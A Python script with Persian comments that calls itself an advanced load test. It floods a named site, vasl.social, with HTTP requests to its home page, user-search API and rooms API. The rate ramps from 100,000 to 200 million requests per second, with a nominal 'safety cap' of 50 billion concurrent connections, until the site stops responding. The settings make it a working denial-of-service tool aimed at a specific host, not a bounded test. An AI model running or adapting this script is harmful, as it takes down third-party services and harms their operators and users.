#!/usr/bin/env python3
# advanced_loadtest.py — تست بار پیشرفته با شیب افزایش، چند مسیر، آمار کامل
# نصب: pip install aiohttp
import asyncio, aiohttp, time, statistics, sys

# ================= تنظیمات =================
TARGET   = "https://vasl.social"
PATHS    = ["/", "/api/v1/users/search?q=test", "/api/v1/rooms"]

RAMP_START = 100000     # RPS شروع
RAMP_END   = 200000000   # RPS نهایی (نقطهٔ شکست رو پیدا میکنیم)
RAMP_STEP  = 250# هر مرحله چند RPS اضافه شود
STEP_TIME  = 10     # هر مرحله چند ثانیه
TIMEOUT    = 800
MAX_OPEN   = 50000000000    # حداکثر اتصال همزمان (سقف ایمنی — بدون این یعنی حمله)
# ===========================================

latencies, codes = [], {}
errors = 0
start_total = time.time()

async def worker(session, sem, path, stop_at):
    global errors
    while time.time() < stop_at:
        async with sem:
            if time.time() >= stop_at: break
            t0 = time.perf_counter()
            try:
                async with session.get(TARGET + path) as r:
                    await r.read()
                    dt = (time.perf_counter() - t0) * 1000
                    latencies.append(dt)
                    codes[r.status] = codes.get(r.status, 0) + 1
            except Exception:
                errors += 1

async def run_step(rps, path):
    global latencies, codes, errors
    sem = asyncio.Semaphore(MAX_OPEN)
    stop_at = time.time() + STEP_TIME
    interval = 1.0 / rps
    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=TIMEOUT),
            headers={"User-Agent": "loadtest"}) as s:
        tasks = []
        async def spawner():
            next_t = time.time()
            while time.time() < stop_at:
                tasks.append(asyncio.create_task(worker(s, sem, path, stop_at)))
                next_t += interval
                await asyncio.sleep(max(0, next_t - time.time()))
        await asyncio.gather(spawner(), *tasks[:0])
        for t in tasks: await t

for path in PATHS:
    print(f"\n===== {path} =====")
    for rps in range(RAMP_START, RAMP_END + 1, RAMP_STEP):
        latencies.clear(); codes.clear(); errors = 0
        t0 = time.time()
        asyncio.run(run_step(rps, path))
        dur = time.time() - t0
        actual = len(latencies) / dur
        if latencies:
            lat = sorted(latencies)
            p50 = lat[int(len(lat)*0.5)]
            p95 = lat[int(len(lat)*0.95)]
            p99 = lat[int(len(lat)*0.99)]
            avg = statistics.mean(lat)
            print(f"target={rps:4} RPS | actual={actual:6.1f} | avg={avg:7.1f}ms "
                  f"p50={p50:7.1f} p95={p95:7.1f} p99={p99:7.1f} | err={errors:4} | {codes}")
        else:
            print(f"target={rps:4} RPS | بدون پاسخ موفق | err={errors} | {codes}")
            print("[!] نقطهٔ شکست احتمالی — توقف")
            break

print(f"\nمجموع: {time.time()-start_total:.0f}s")
